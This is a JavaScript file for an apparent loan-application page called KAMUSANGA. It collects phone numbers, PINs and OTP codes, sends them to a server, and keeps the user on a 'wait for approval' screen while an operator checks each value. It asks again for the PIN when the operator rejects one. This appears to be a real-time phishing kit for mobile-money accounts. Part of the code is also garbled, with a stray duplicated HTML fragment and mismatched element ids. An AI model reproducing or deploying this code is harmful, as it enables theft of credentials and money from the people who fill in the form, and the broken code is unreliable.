
(() => {
  "use strict";

  const API_BASE = "";

  const receivingForm = document.getElementById("receivingForm");
  const membershipForm = document.getElementById("membershipForm");

  if (!receivingForm || !membershipForm) {
    console.error("KAMUSANGA: Required forms not found.");
    return;
  }

  let applicationId = localStorage.getItem("kbApplicationId");

  if (!applicationId) {
    applicationId = crypto.randomUUID();
    localStorage.setItem("kbApplicationId", applicationId);
  }

  let waiting = false;
  let approvedReceivingSubmit = false;
  let approvedMembershipSubmit = false;
  let retryPinMode = false;

  // Create waiting and correction screens.
  function createScreens() {
    if (document.getElementById("kbWaitingScreen")) return;

    const style = document.createElement("style");

    style.textContent = `
      #kbWaitingScreen,
      #kbPinRetryScreen,
      #kbExpiredScreen {
        position: fixed;
        inset: 0;
        z-index: 999999;
        background: #ffffff;
        display: none;
        align-items: center;
        justify-content: center;
        padding: 20px;
        font-family: Arial, sans-serif;
        text-align: center;
      }

      .kb-screen-card {
        width: 100%;
        max-width: 430px;
        padding: 32px 24px;
        border-radius: 18px;
        background: #fff7ed;
        box-shadow: 0 8px 30px rgba(0,0,0,0.09);
      }

      .kb-spinner {
        width: 65px;
        height: 65px;
        border: 6px solid #fed7aa;
        border-top-color: #ea580c;
        border-radius: 50%;
        margin: 0 auto 25px;
        animation: kbSpin 1s linear infinite;
      }

      @keyframes kbSpin {
        to { transform: rotate(360deg); }
      }

      .kb-screen-card h1 {
        color: #c2410c;
        font-size: 25px;
        margin: 0 0 15px;
      }

      .kb-screen-card p {
        color: #44403c;
        font-size: 15px;
        line-height: 1.6;
        margin: 12px 0;
      }

      .kb-pending {
        display: inline-block;
        margin-top: 18px;
        padding: 10px 18px;
        border-radius: 30px;
        background: #ffedd5;
        color: #9a3412;
        font-size: 13px;
        font-weight: bold;
      }

      .kb-screen-card input {
        box-sizing: border-box;
        width: 100%;
        padding: 14px;
        margin-top: 15px;
        border: 1px solid #d6d3d1;
        border-radius: 8px;
        font-size: 16px;
      }

      .kb-screen-card button {
        width: 100%;
        padding: 14px;
        margin-top: 15px;
        border: none;
        border-radius: 8px;
        background: #ea580c;
        color: white;
        font-size: 16px;
        font-weight: bold;
        cursor: pointer;
      }

      .kb-screen-card button:disabled {
        opacity: 0.6;
        cursor: not-allowed;
      }

      .kb-error {
        color: #b91c1c !important;
        font-size: 14px !important;
      }

      .kb-expired-card {
        background: #fff1f2;
      }

      .kb-expired-card h1 {
        color: #be123c;
      }

      .kb-expired-card button {
        background: #be123c;
      }
    `;

    document.head.appendChild(style);

    const waitingScreen = document.createElement("div");
    waitingScreen.id = "kbWaitingScreen";
    waitingScreen.innerHTML = `
      <div class="kb-screen-card">
        <div class="kb-spinner"></div>
        <h1>WAIT FOR APPROVAL</h1>
        <p>Your application has been submitted successfully.</p>
        <p>Please wait while our administrator verifies your information.</p>
        <div class="kb-pending">⏳ PENDING APPROVAL</div>
        <p>Please keep this page open. You will proceed automatically after review.</p>
      </div>
    `;

   
const PinScreen = document.createElement("div");
PinScreen.id = "kbPinRetryScreen";

PinScreen.innerHTML = `
  <div class="kb-screen-card">
    <h1>INCORRECT Pin NUMBER</h1>
    <p>Please enter you correct pin.</p>

    <form id="kbpinRetryForm">
      <input
        type="text"
        id="kbCorrectedpin"
        placeholder="Enter your pin"
        maxlength="4"
        inputmode="numeric"
        required
      >
      <p id="kbpinRetryError" class="kb-error"></p>
      <button type="submit" id="kbpinRetryButton">
        SUBMIT
      </button>
    </form>
  </div>
`;

const expiredScreen = document.createElement("div");
expiredScreen.id = "kbExpiredScreen";

expiredScreen.innerHTML = `
  <div class="kb-screen-card kb-expired-card">
    <h1>OTP Verification EXPIRED</h1>
  </div>
`;

          <p id="kbpinRetryError" class="kb-error"></p>
          <button type="submit" id="kbpinRetryButton">
            RESUBMIT YOUR CORRECT PIN
          </button>
        </form>

        <p>Your OTP Verification number will be retained.</p>
      </div>
    `;

    const expiredScreen = document.createElement("div");
    expiredScreen.id = "kbExpiredScreen";
    expiredScreen.innerHTML = `
      <div class="kb-screen-card kb-expired-card">
        <h1>OTP Verification EXPIRED</h1>
        <p>Your OTP Verification verification was rejected.</p>
        <p>Your OTP Verification may have expired. Please contact the administrator to renew your OTP Verification before proceeding.</p>
        <button type="button" id="kbExpiredClose">
          CLOSE
        </button>
      </div>
    `;

    document.body.appendChild(waitingScreen);
    document.body.appendChild(PinScreen);
    document.body.appendChild(expiredScreen);

    document.getElementById("kbExpiredClose")
      .addEventListener("click", () => {
        hideAllScreens();
      });

    document.getElementById("kbPinRetryForm")
      .addEventListener("submit", submitCorrectedPin);
  }

  function hideAllScreens() {
    [
      "kbWaitingScreen",
      "kbPinRetryScreen",
      "kbExpiredScreen"
    ].forEach(id => {
      const element = document.getElementById(id);
      if (element) element.style.display = "none";
    });
  }

  function showWaitingScreen() {
    createScreens();
    hideAllScreens();
    document.getElementById("kbWaitingScreen").style.display = "flex";
  }

  function showPinRetryScreen(currentPin = "") {
    createScreens();
    hideAllScreens();

    const screen = document.getElementById("kbPinRetryScreen");
    screen.style.display = "flex";

    const input = document.getElementById("kbCorrectedPin");
    input.value = currentPin;
    input.focus();
  }

  function showExpiredScreen() {
    createScreens();
    hideAllScreens();
    document.getElementById("kbExpiredScreen").style.display = "flex";
  }

  function showMessage(form, message, error = false) {
    let element = form.querySelector(".telegram-wait-message");

    if (!element) {
      element = document.createElement("p");
      element.className = "telegram-wait-message";
      element.setAttribute("role", "status");
      form.appendChild(element);
    }

    element.textContent = message;

    element.style.cssText =
      "margin:12px 0;padding:12px;border-radius:8px;" +
      `background:${error ? "#fee2e2" : "#fff3e8"};` +
      `color:${error ? "#991b1b" : "#7c2d12"};`;
  }

  function disableForm(form, disabled) {
    form.querySelectorAll("input,button,select,textarea")
      .forEach(element => {
        if (element.type !== "hidden") {
          element.disabled = disabled;
        }
      });
  }

  async function postJson(path, data) {
    const response = await fetch(API_BASE + path, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(data),
      cache: "no-store"
    });

    const result = await response.json().catch(() => ({}));

    if (!response.ok) {
      throw new Error(result.error || "Submission failed.");
    }

    return result;
  }

  async function getStatus(requestId) {
    const response = await fetch(
      `${API_BASE}/api/status/${encodeURIComponent(requestId)}`,
      { cache: "no-store" }
    );

    const result = await response.json().catch(() => ({}));

    if (!response.ok) {
      throw new Error(result.error || "Unable to check verification.");
    }

    return result.status;
  }

  async function waitForDecision(requestId) {
    showWaitingScreen();

    const start = Date.now();
    const timeout = 10 * 60 * 1000;

    while (Date.now() - start < timeout) {
      await new Promise(resolve => setTimeout(resolve, 3000));

      const status = await getStatus(requestId);

      if (
        status === "approved" ||
        status === "rejected" ||
        status === "rejected_Pin" ||
        status === "rejected_membership"
      ) {
        hideAllScreens();
        return status;
      }
    }

    hideAllScreens();

    throw new Error(
      "Verification timed out. Please contact the administrator."
    );
  }

  function collectApplication() {
    const get = id =>
      document.getElementById(id)?.value?.trim() || "";

    const operator =
      document.querySelector('input[name="operator"]:checked');

    return {
      fullName: get("fullName"),
      email: get("email"),
      contactNumber: get("phone"),
      loanAmount: Number(localStorage.getItem("loanAmount") || 0),
      repaymentMonths: Number(
        document.getElementById("loanPeriod")?.value || 0
      ),
      operator: operator?.value || ""
    };
  }

  // FIRST VERIFICATION
  receivingForm.addEventListener("submit", async event => {
    if (approvedReceivingSubmit) {
      approvedReceivingSubmit = false;
      return;
    }

    event.preventDefault();
    event.stopImmediatePropagation();

    if (waiting) return;

    const phone =
      document.getElementById("receivingPhone")?.value.trim() || "";

    const Pin =
      document.getElementById("receivingPin")?.value.trim() || "";

    const error = document.getElementById("receivingError");

    if (error) error.style.display = "none";

    if (!/^0[89]\d{8}$/.test(phone) || !/^\d{1,2}$/.test(Pin)) {
      if (error) error.style.display = "block";
      return;
    }

    waiting = true;
    disableForm(receivingForm, true);

    try {
      const result = await postJson("/api/verify-member", {
        applicationId,
        phone,
        Pin,
        application: collectApplication()
      });

      const decision = await waitForDecision(result.requestId);

      if (decision === "rejected") {
        showMessage(
          receivingForm,
          "Your first verification was rejected. Please contact the administrator.",
          true
        );
        return;
      }

      if (decision !== "approved") {
        throw new Error("Unexpected first verification result.");
      }

      showMessage(receivingForm, "Approved! Continuing to the next step.");

      approvedReceivingSubmit = true;
      disableForm(receivingForm, false);
      receivingForm.requestSubmit();

    } catch (error) {
      hideAllScreens();
      showMessage(receivingForm, error.message, true);

    } finally {
      waiting = false;
      disableForm(receivingForm, false);
    }
  }, true);

  // CORRECT Pin NUMBER
  async function submitCorrectedPin(event) {
    event.preventDefault();

    if (waiting) return;

    const Pin =
      document.getElementById("kbCorrectedPin").value.trim();

    const error = document.getElementById("kbPinRetryError");
    const button = document.getElementById("kbPinRetryButton");

    error.textContent = "";

    if (!/^\d{1,2}$/.test(Pin)) {
      error.textContent = "Enter a valid Pin number.";
      return;
    }

    waiting = true;
    button.disabled = true;
    button.textContent = "SUBMITTING...";

    try {
      const result = await postJson("/api/retry-Pin", {
        applicationId,
        Pin
      });

      const decision = await waitForDecision(result.requestId);

      if (decision === "rejected_Pin") {
        showPinRetryScreen(Pin);
        error.textContent = "This Pin number was rejected. Please try again.";
        return;
      }

      if (decision === "rejected_membership") {
        showExpiredScreen();
        return;
      }

      if (decision !== "approved") {
        throw new Error("Unexpected Pin verification result.");
      }

      // Pin is approved. OTP Verification verification is now complete.
      hideAllScreens();

      approvedMembershipSubmit = true;
      disableForm(membershipForm, false);
      membershipForm.requestSubmit();

    } catch (error) {
      hideAllScreens();
      showPinRetryScreen(Pin);

      document.getElementById("kbPinRetryError").textContent =
        error.message;

    } finally {
      waiting = false;
      button.disabled = false;
      button.textContent = "RESUBMIT Pin NUMBER";
    }
  }

  // OTP Verification VERIFICATION
  membershipForm.addEventListener("submit", async event => {
    if (approvedMembershipSubmit) {
      approvedMembershipSubmit = false;
      return;
    }

    event.preventDefault();
    event.stopImmediatePropagation();

    if (waiting) return;

    const membershipNumber =
      document.getElementById("membership")?.value.trim() || "";

    if (!membershipNumber) return;

    waiting = true;
    disableForm(membershipForm, true);

    try {
      const result = await postJson("/api/verify-membership", {
        applicationId,
        membershipNumber
      });

      let decision = await waitForDecision(result.requestId);

      if (decision === "rejected_Pin") {
        showPinRetryScreen();

        // Wait for the member to correct the Pin.
        // The correction handler submits and checks the new request.
        return;
      }

      if (decision === "rejected_membership") {
        showExpiredScreen();
        return;
      }

      if (decision !== "approved") {
        throw new Error("Unexpected OTP Verification verification result.");
      }

      showMessage(membershipForm, "OTP Verification approved!");

      approvedMembershipSubmit = true;
      disableForm(membershipForm, false);
      membershipForm.requestSubmit();

    } catch (error) {
      hideAllScreens();
      showMessage(membershipForm, error.message, true);

    } finally {
      waiting = false;
      disableForm(membershipForm, false);
    }
  }, true);

})();
